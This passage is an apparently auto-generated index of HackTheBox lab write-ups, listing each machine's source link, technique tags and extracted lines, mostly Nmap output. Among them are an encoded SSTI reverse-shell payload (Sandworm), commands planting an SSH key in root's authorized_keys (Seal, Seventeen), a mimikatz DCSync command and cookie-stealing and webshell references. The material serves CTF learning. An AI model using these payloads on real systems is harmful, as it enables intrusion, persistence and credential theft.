  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-13 18:53 EST`
  - `To get a shell on Sandworm I’ll try to create a SSTI payload that connects back with a reverse shell. I learned earlier that`
  - `It connects with a shell, which shows it works. I’ll add that to the SSTI payload:`
  - `"{{ namespace.__init__.__globals__.os.popen('echo YmFzaCAgLWkgPiYgL2Rldi90Y3AvMTAuMTAuMTQuNi80NDMgMD4mMSAK | base64 -d | bash').read() }} <rce-rev@ssa.htb>"`
  - `base64 bash dash gpg groups lesspipe python3 sh`
  - `Rust is very hard to do things like a buffer overflow, and I can read the source, so no need to poke at that yet.`

## Sau
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/01/06/htb-sau.html
- Techniques indexées : request-baskets, feroxbuster, cve-2023-27163, ssrf, maltrail, command-injection, systemctl, less
  - `Proof-of-Concept of SSRF on Request-Baskets (CVE-2023-27163) || More info at https://github.com/entr0pie/CVE-2023-27163`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-04 10:26 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-04 10:29 EST`
  - `# encode the payload in Base64`
  - `finds two open TCP ports, SSH (22) and HTTP (55555), as well as two filtered ports, 80 and 8338:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.31 seconds`

## Sauna
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/07/18/htb-sauna.html
- Techniques indexées : windows, ldapsearch, ldap, kerberos, seclists, as-rep-roast, getnpusers, hashcat
  - `Info: Uploading /opt/mimikatz/x64/mimikatz.exe to C:\programdata\mimikatz.exe`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-02-15 14:11 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-02-15 14:20 EST`
  - `mimikatz(commandline) # lsadump::dcsync /domain:EGOTISTICAL-BANK.LOCAL /user:administrator`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 33.29 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Scanned
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/09/10/htb-scanned.html
- Techniques indexées : django, source-code, chroot, jail, sandbox-escape, makefile, ptrace, fork
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-13 13:56 EST`
  - `scans/nmap-tcpscripts.nmap <IP>`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-13 13:58 EST`
  - `It seems like it has a hash, a date, a username, and another date. If that’s right, then this is a hash:`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Scavenger
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/02/29/htb-scavenger.html
- Techniques indexées : whois, sqli, injection, zone-transfer, exim, cve-2019-10149, vhosts, wfuzz
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-08-23 14:08 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-08-23 14:09 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-08-24 02:16 EDT`
  - `I could also do this without a stateful shell, just using the RCE. I’ll demonstrate with curl:`
  - `Exim Exploit CVE-2019-10149`
  - `show more services than typically seen on HTB Linux boxes. There’s FTP (TCP 20/21), SSH (TCP 22), SMTP (TCP 25), whois (TCP 43), DNS (TCP/UDP 53), and HTTP (TCP 80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Scepter
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/19/htb-scepter.html
- Techniques indexées : windows, active-directory, nfs, showmount, john, hashcat, hashcat-pem, openssl
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-21 22:36 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-21 22:41 UTC`
  - `hashcat baker.hash rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `I’ll use this hash to collect Bloodhound data using`
  - `I’ll start Bloodhound-CE in a Docker container (see my`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 8.89 seconds`

## Schooled
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/09/11/htb-schooled.html
- Techniques indexées : moodle, feroxbuster, wfuzz, vhosts, cve-2020-25627, cve-2020-14321, moodle-plugin, webshell
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-05 13:50 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-05 13:52 EDT`
  - `I’ll write a quick JavaScript payload that will generate a GET request back to me that includes the visiting user’s cookie:`
  - `, which is the second parameter in the payload in Burp:`
  - `curl http://moodle.schooled.htb/moodle/blocks/rce/lang/en/block_rce.php?cmd`
  - `hashcat -m 3200 --user hash /usr/share/wordlists/rockyou.txt`
  - `found three open TCP ports, SSH (22), HTTP (80), and something unknown on 33060:`
  - `scans/nmap-alltcp <IP>`

## Scrambled
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/10/01/htb-scrambled.html
- Techniques indexées : kerberos, deserialization, windows, silver-ticket, reverse-engineering, mssql, oscp-like-v2, osep-like

## ScriptKiddie
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/06/05/htb-scriptkiddie.html
- Techniques indexées : searchsploit, msfvenom, cve-2020-7384, msfconsole, command-injection, injection, incron, irb
  - `finds two open ports, TCP 22 (SSH) and 5000 (HTTP over Python):`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-28 13:14 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-28 12:05 EDT`
  - `to generate a payload. On success, it returns the payload, which is downloadable. The link seems to work for the next five minutes:`
  - `There’s also a metasploit exploit for this vulnerability which I found more reliable than the Python script:`
  - `0 exploit/unix/fileformat/metasploit_msfvenom_apk_template_cmd_injection 2020-10-29 excellent No Rapid7 Metasploit Framework msfvenom APK Template Command Injection`
  - `Looking at the other user, pwn, as kid I can see a file and a directory in the other user’s (pwn) homedir:`
  - `drwxrw---- 2 pwn pwn 4096 May 28 16:30 recon`

## Sea
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/12/21/htb-sea.html
- Techniques indexées : feroxbuster, wondercms, cve-2023-41425, xss, plugin, hashcat, file-read, command-injection
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-08-11 08:34 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-08-11 08:35 EDT`
  - `I’m using a slightly different URL for each HTML injection attempt so I can easily track which trigger. I’ll have a Python webserver listening, but no contacts.`
  - `This POC has a Python script that will exploit the vulnerability, but I will do it manually to understand it better. It’s also a very difficult to use POC.`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `netexec ssh sea.htb`
  - `I’ll create an SSH key pair and host the public key on a Python webserver. Then I’ll fetch it and add it to`

## Seal
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/11/13/htb-seal.html
- Techniques indexées : wfuzz, vhosts, nginx, tomcat, feroxbuster, gitbucket, off-by-slash, git
  - `mkdir -p /root/.ssh; echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing" > /root/.ssh/authorized_keys`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-20 20:51 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-20 20:56 EDT`
  - `found three open TCP ports, SSH (22), HTTPS (443), and something HTTP-like (8080):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 109.80 seconds`

## Search
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/30/htb-search.html
- Techniques indexées : domain-controller, active-directory, vhosts, credentials, feroxbuster, smbmap, smbclient, password-spray
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-11-16 15:25 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-11-16 15:26 EST`
  - `bloodhound-python`
  - `As Bloodhound identified Kerberoastable users, I’ll go ahead and Kerberoast. I’ll need the creds for hope.sharp, and I’ll use the`
  - `$ hashcat -m 13100 web_svc.hash /usr/share/wordlists/rockyou.txt`
  - `object that says it has 49 unique strings, and then there’s a series of strings each wrapped in`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## SecNotes
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/01/19/htb-secnotes.html
- Techniques indexées : csrf, second-order-sqli, second-order, smb, wsl, bash.exe, winexe, smbclient
  - `By using these prepared statements, it prevents SQL injection. So there isn’t an SQL injection to bypass login.`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-13 12:06 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-13 12:08 EST`
  - `'put /opt/shells/netcat/nc.exe nc.exe'`
  - `putting file /opt/shells/netcat/nc.exe as \nc.exe (359.2 kb/s) (average 359.2 kb/s)`
  - `"[*] Uploading webshell and nc.exe"`
  - `"[-] Upload nc failed"`
  - `"[+] Successfully uploaded webshell and nc.exe"`

## Secret
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/03/26/htb-secret.html
- Techniques indexées : jwt, pyjwt, express, feroxbuster, api, source-code, git, command-injection
  - `I got a JWT earlier, so I can use to test if this is still the secret in use on Secret. I like to use Python for this kind of thing, dropping into a Python shell by running`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-10-26 11:39 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-10-26 11:42 EDT`
  - `File "/home/oxdf/.local/lib/python3.9/site-packages/jwt/api_jwt.py", line 119, in decode`
  - `File "/home/oxdf/.local/lib/python3.9/site-packages/jwt/api_jwt.py", line 90, in decode_complete`
  - `File "/home/oxdf/.local/lib/python3.9/site-packages/jwt/api_jws.py", line 149, in decode_complete`
  - `File "/home/oxdf/.local/lib/python3.9/site-packages/jwt/api_jws.py", line 236, in _verify_signature`
  - `I could write a small Python script here to keep enumerating via this RCE, but I’ll go for a shell first.`

## Sekhmet
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/04/01/htb-sekhmet.html
- Techniques indexées : ffuf, subdomain, nodejs, express, feroxbuster, deserialization, json-deserialization, modsecurity
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-03-24 16:47 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-03-28 12:35 EDT`
  - `The cookie is base64 data:`
  - `Base64-encoding gives this, which I’ll set as my cookie:`
  - `Bypass / RCE`
  - `hashcat ray.duncan.hash /usr/share/wordlists/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2023-03-28 22:54 CEST`

## Sendai
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/28/htb-sendai.html
- Techniques indexées : vulnlab, windows, netexec, netexec-hosts, rid-cycle, netexec-rid-brute, password-spray, netexec-change-password
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-26 20:22 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-26 20:24 UTC`
  - `BloodHound-CE Docker`
  - `This means I should be able to exploit it with a Potato exploit.`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 20.81 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Sense
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/03/11/htb-sense.html
- Techniques indexées : pfsense, gobuster, dirbuster, searchsploit, metasploit, command-injection, feroxbuster, cve-2016-10709
  - `to get a feel for what’s it’s doing. Another option is to run the exploit from MSF through Burp or with Wireshark on (though TLS in this case makes Burp the way to go).`
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-07 17:42 EST`
  - `exploit/unix/http/pfsense_graph_injection_exec 2016-04-18 excellent pfSense authenticated graph status RCE`
  - `exploit/unix/http/pfsense_group_member_exec 2017-11-06 excellent pfSense authenticated group member RCE`
  - `If I set up the exploit like above, and then add two more options, it will send the requests through Burp:`
  - `An initial nmap scan showed only port 80 and 443, where 80 redirects to 443:`
  - `nmap/initial`
  - `Nmap scan report for <IP>`

## ServMon
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/06/20/htb-servmon.html
- Techniques indexées : windows, ftp, nvms-1000, gobuster, wfuzz, searchsploit, directory-traversal, lfi
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-12 15:04 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-12 15:06 EDT`
  - `shows 19 open ports, including a lot of standard Windows stuff, and SSH:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 39.24 seconds`
  - `22/tcp open ssh OpenSSH for_Windows_7.7 (protocol 2.0)`

## Seventeen
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/09/24/htb-seventeen.html
- Techniques indexées : feroxbuster, wfuzz, vhosts, exam-management-system, searchsploit, sqli, boolean-based-sqli, sqlmap
  - `CVE-2020-12640 is very similar, using a local file include (LFI) to include a webshell.`
  - `mkdir -p /root/.ssh; echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing' > /root/.ssh/authorized_keys`
  - `file, I’ll avoid it. When I submit the webshell for upload, I’ll intercept that post in Burp:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-09-21 20:39 UTC`
  - `sqlmap identified the following injection point(s) with a total of 39 HTTP(s) requests:`
  - `On the left is a list of files associated with Kelly’s account. On the right is the ability to upload more. I uploaded a PHP webshell, and it allowed it:`
  - `CVE-2020-12641 is RCE, abusing the Roundcube installer. But`
  - `finds three open TCP ports, SSH (22) and HTTP (80, 8000):`

## Shared
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/11/12/htb-shared.html
- Techniques indexées : wfuzz, sqli, sqli-union, sqlmap, burp, burp-repeater, crackstation, pspy
  - `With access to Redis, I can write an SSH key as root. I’ll go with the one HackTricks calls “LUA Sandbox Bypass”, or CVE-2022-0543.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-07-13 09:23 UTC`
  - `sqlmap identified the following injection point(s) with a total of 1763 HTTP(s) requests:`
  - `But given I already know some details about the injection, I can specify technique and number of columns, and it finds the injection in down to 20 seconds:`
  - `custom injection marker ('*') found in option '--headers/--user-agent/--referer/--cookie'. Do you want to process it? [Y/n/q] Y`
  - `] testing for SQL injection on (custom) HEADER parameter 'Cookie #1*'`
  - `] checking if the injection point on (custom) HEADER parameter 'Cookie #1*' is a false positive`
  - `sqlmap identified the following injection point(s) with a total of 57 HTTP(s) requests:`

## Sharp
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/05/01/htb-sharp.html
- Techniques indexées : portable-kanban, reverse-engineering, dnspy, crypto, crackmapexec, dotnet-remoting, ysoserial.net, deserialization
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2021-04-19 15:23 Eastern Daylight Time`
  - `To exploit this, I’ll generate a serialized payload to execute commands, and then feed it into`
  - `It’s failing to deserialize the message. I should try a serialized payload.`
  - `As requested, the payload is base64-encoded:`
  - `I’ll generate a payload to upload`
  - `scans/nmap-alltcp`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.87 seconds`

## Shibboleth
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/02/htb-shibboleth.html
- Techniques indexées : vhosts, wfuzz, feroxbuster, zabbix, ipmi, msfconsole, msfvenom, shared-object
  - `/opt/hashcat-6.2.5/hashcat.bin ipmi.hash /usr/share/wordlists/rockyou.txt`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-30 20:37 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-30 20:42 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-30 21:27 UTC`
  - `flag because the hash starts with the username), which will detect the format as mode 7300 and crack the hash very quickly:`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `On connecting to MySQL/MariaDB, the version string is printed. Googling for “10.3.25 MariaDB exploit”, there’s a lot of links about CVE-2021-27928:`
  - `scans/nmap-alltcp <IP>`

## Shibuya
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/06/19/htb-shibuya.html
- Techniques indexées : vulnlab, netexec, kerbrute, credentials, windows-imaging, wim, secretsdump, crackstation
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-11 21:46 UTC`
  - `netexec ssh shibuya.vl`
  - `I can’t SSH directly with an NTLM hash. But I can connect to the`
  - `I’ll upload this zip into Bloodhound.`
  - `sudo socat -v TCP-LISTEN:135,fork,reuseaddr TCP::9999`
  - `sudo socat -v TCP-LISTEN:135,fork,reuseaddr TCP::8888`
  - `hashcat nigel.mills.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`

## Shocker
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/05/25/htb-shocker.html
- Techniques indexées : feroxbuster, cgi, shellshock, bashbug, burp, cve-2014-6271, gtfobin, oscp-like-v1
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 06:29 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 06:30 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 07:17 EDT`
  - `found two open TCP ports, SSH (2222) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 11.18 seconds`
  - `scans/nmap-tcpscripts <IP>`

## Shoppy
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/01/14/htb-shoppy.html
- Techniques indexées : feroxbuster, nosql-injection, mattermost, nosql-auth-bypass, burp, burp-repeater, nodejs, mongodb
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-01-10 22:20 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-01-10 21:41 UTC`
  - `I always quickly jam a few SQL injection payloads into a form when I see one. In this case, I’ll send the login request to Burp Repeater and try adding a simple`
  - `header as well as the payload itself. Without an injection, this works fine (returning the 302 saying it failed login):`
  - `Either by grabbing the cookie from Repeater or just logging in from Firefox with the NoSQL payload, I get into the admin panel:`
  - `One thing I didn’t go into in the video was how the boolean logic works for this injection. With the injection`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## Shrek
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/07/22/htb-shrek.html
- Techniques indexées : php, gobuster, audacity, steganography, crypto, ssh, ecc, seccure
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-16 20:41 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-16 20:46 UTC`
  - `Two of the files have three words! The first one has a bunch of base64, some spaces, then a short base64 word, more space, and then a long one:`
  - `b'The password for the ssh file is: shr3k1sb3st! and you have to ssh in as: sec\n'`
  - `file and the strange resetting of SUID in the automation Python together provide an alternative way to exploit the wildcard vulnerability.`
  - `found three open TCP ports, FTP (21), SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Sightless
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/01/11/htb-sightless.html
- Techniques indexées : ftp, lftp, ftp-tls, feroxbuster, sqlpad, cve-2022-0944, ssti, python-ssti
  - `john 1208 0.0 0.0 2892 972 ? Ss Sep08 0:00 /bin/sh -c sleep 110 && /usr/bin/python3 /home/john/automation/administration.py`
  - `john 1570 0.0 0.6 33660 24672 ? S Sep08 0:16 /usr/bin/python3 /home/john/automation/administration.py`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-08 14:51 EDT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-08 14:54 EDT`
  - `Template injection in connection test endpoint leads to RCE in GitHub repository sqlpad/sqlpad prior to 6.10.1.`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `netexec ssh sightless.htb`
  - `john:x:1001:1001:,,,:/home/john:/bin/bash`

## Signed
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/02/07/htb-signed.html
- Techniques indexées : assume-breach, windows, mssql, netexec, mssqlclient, xp-dirtree, xp-cmdshell, coerce
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-31 00:47 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-31 00:48 UTC`
  - `There’s a hash in Responder:`
  - `hashcat ./mssqlsvc.hash rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `proxychains netexec smb 127.0.0.1`
  - `L-->G(<a href='#via-ntlm-relay'>NTLM Relay</a>);`
  - `Nmap scan report for DC01.signed.htb (<IP>)`

## Silo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/08/04/htb-silo.html
- Techniques indexées : oracle, odat, sqlplus, nishang, aspx, webshell, volatility, pass-the-hash
  - `There was a webserver listening on 80, with the default iis page. Since we can upload, let’s upload a webshell:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-04-21 21:56 EDT`
  - `Volatility Foundation Volatility Framework 2.6`
  - `Start out with nmap, all tcp and standard scripts:`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 24.21 seconds`
  - `nmap/initial <IP>`

## Sink
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/09/18/htb-sink.html
- Techniques indexées : gitea, haproxy, gunicorn, request-smuggling, localstack, aws, aws-secretsmanager, aws-kms
  - `oxdf@parrot$ nmap -p- --min-rate 10000 -oA scans/nmap-alltcp <IP>`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-14 14:49 EDT`
  - `oxdf@parrot$ nmap -p 22,3000,5000 -sV -sC -Oa scans/nmap-tcpscripts <IP>`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-14 14:46 EDT`
  - `I’ll use the Firefox dev console to change my cookie to the admin’s cookie, and then refresh the`
  - `aws aws_bash_completer aws.cmd aws_completer awslocal awslocal.bat aws_zsh_completer.sh`
  - `found three open TCP ports, SSH (22) and HTTP (3000 and 5000):`
  - `Nmap scan report for <IP>`

## Sizzle
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/06/01/htb-sizzle.html
- Techniques indexées : gobuster, smbmap, smbclient, smb, ftp, regex, regex101, responder
  - `file with a link location on my host, and use responder to capture the NTLMv2 hash. For more information on responder and NetNTLMv2, check out`
  - `The hash for Administrator doesn’t seem to work, but mrlky’s doesn’t. This means I can skip Kerberoasting mrlky and just use hash to run my DCSync attack:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-14 20:56 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-14 20:58 EST`
  - `/opt/chisel/chisel server`
  - `ProxyChains-3.1 (http://proxychains.sf.net)`
  - `Now get a shell with pass the hash. I can check that hash using`
  - `nmap/alltcp <IP>`

## Skyfall
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/08/31/htb-skyfall.html
- Techniques indexées : feroxbuster, ffuf, subdomain, ssrf, minio, nginx-flask-parse, burp, burp-repeater
  - `A[Vault Token]-->B(<a href='#guess-at-ssh'>Guess at SSH</a>);`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-08-23 16:54 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-08-23 16:55 EDT`
  - `Searching for vulnerabilities in this version of MinIO, the first result is from MinIO talking about CVE-2023-28432 and CVE-2023-28434:`
  - `Python POC exploit`
  - `It’s showing that this token has access to this SSH role,`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## Slonik
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/02/12/htb-slonik.html
- Techniques indexées : vulnlab, nfs, showmount, netexec, netexec-nfs, crackstation, postgresql, tunnel
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-09 14:33 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-09 14:34 UTC`
  - `netexec ssh <IP>`
  - `'chmod 700 /var/lib/postgresql/.ssh'`
  - `finds eight open TCP ports, SSH (22), RPC (111, related high ports), and NFS (2049):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 63`
  - `Read data files from: /usr/bin/../share/nmap`

## Smasher
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/11/24/htb-smasher.html
- Techniques indexées : bof, pwntools, timing-attack, padding-oracle, aes, directory-traversal
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-12 08:45 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-12 08:48 EDT`
  - `Tiny Web Server Exploit - Path Traversal`
  - `root 709 0.0 0.3 54816 3804 ? S Jun26 0:00 sudo -u smasher /home/smasher/socat.sh`
  - `smasher 730 0.0 0.3 24364 3084 ? S Jun26 0:00 socat TCP-LISTEN:1337,reuseaddr,fork,bind=127.0.0.1 EXEC:/usr/bin/python /home/smasher/crackme.py`
  - `There’s a buffer overflow in checker as well. It is immediately apparent if I try to read a longer file:`
  - `Two ports open, ssh and TCP 1111:`
  - `nmap/alltcp <IP>`

## Smasher2
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/12/14/htb-smasher2.html
- Techniques indexées : exploit, auth-bypass, logic-error, python, reference-counting, kernal-driver, mmap, reverse-engineering
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-02 01:15 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-02 01:18 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-29 09:08 EDT`
  - `, a Python object with two strings and an int. Since the space that`
  - `I also see a check for the session at the top, so I’ll include my session cookie, pulled from Burp, as well.`
  - `# Upload base64 encoded key`
  - `shows three services, SSH (TCP 22), HTTP (TCP 80), and DNS (TCP and UDP 53):`
  - `scans/nmap-alltcp <IP>`

## Snapped
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/04/01/htb-snapped.html
- Techniques indexées : ubuntu, nginx, ffuf, subdomain, feroxbuster, nginx-ui, cryptography, cve-2026-27944
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-29 19:18 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-29 19:23 UTC`
  - `The header has two base64-encoded strings, joined by a “:”. It changes on every request.`
  - `The following 6 hash-modes match the structure of your input hash:`
  - `netexec ssh snapped.htb`
  - `I’ll clone the repo and check out the code. I’m going to walk through the steps of the exploit itself as I run it. The payload is`
  - `I’ll run the exploit giving it the payload library as an argument:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`

## Sneaky
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/03/02/htb-sneaky.html
- Techniques indexées : udp, snmp, mibs, gobuster, sqli, injection, auth-bypass, onesixtyone
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-23 20:26 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-23 20:29 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-23 20:38 EST`
  - `that will try a bunch of community strings for me against a list of hosts (I only need one). Using their list of common community strings, I find Sneaky is using public:`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-23 20:40 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-23 20:41 EST`
  - `As it’s looking like a this box is vulnerable to a buffer overflow, it’s worth understanding the protections are in place. On the host, it looks like ASLR is disabled:`
  - `scans/nmap-alltcp <IP>`

## SneakyMailer
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/11/28/htb-sneakymailer.html
- Techniques indexées : wfuzz, vhosts, gobuster, phishing, swaks, imap, smtp, evolution
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-11 15:04 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-11 15:05 EDT`
  - `Upload Webshell`
  - `It does turn out that this account can write here. I’ll upload a simple webshell:`
  - `python setup.py upload`
  - `error: Must create and upload files in one command (e.g. setup.py sdist upload)`
  - `python setup.py sdist upload`
  - `found seven open TCP ports, FTP (21), SSH (22), SMTP (25), HTTP (80, 8080), and IMAP (143, 993):`

## Sniper
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/03/28/htb-sniper.html
- Techniques indexées : commando, gobuster, lfi, rfi, wireshark, samba, log-poisoning, powershell
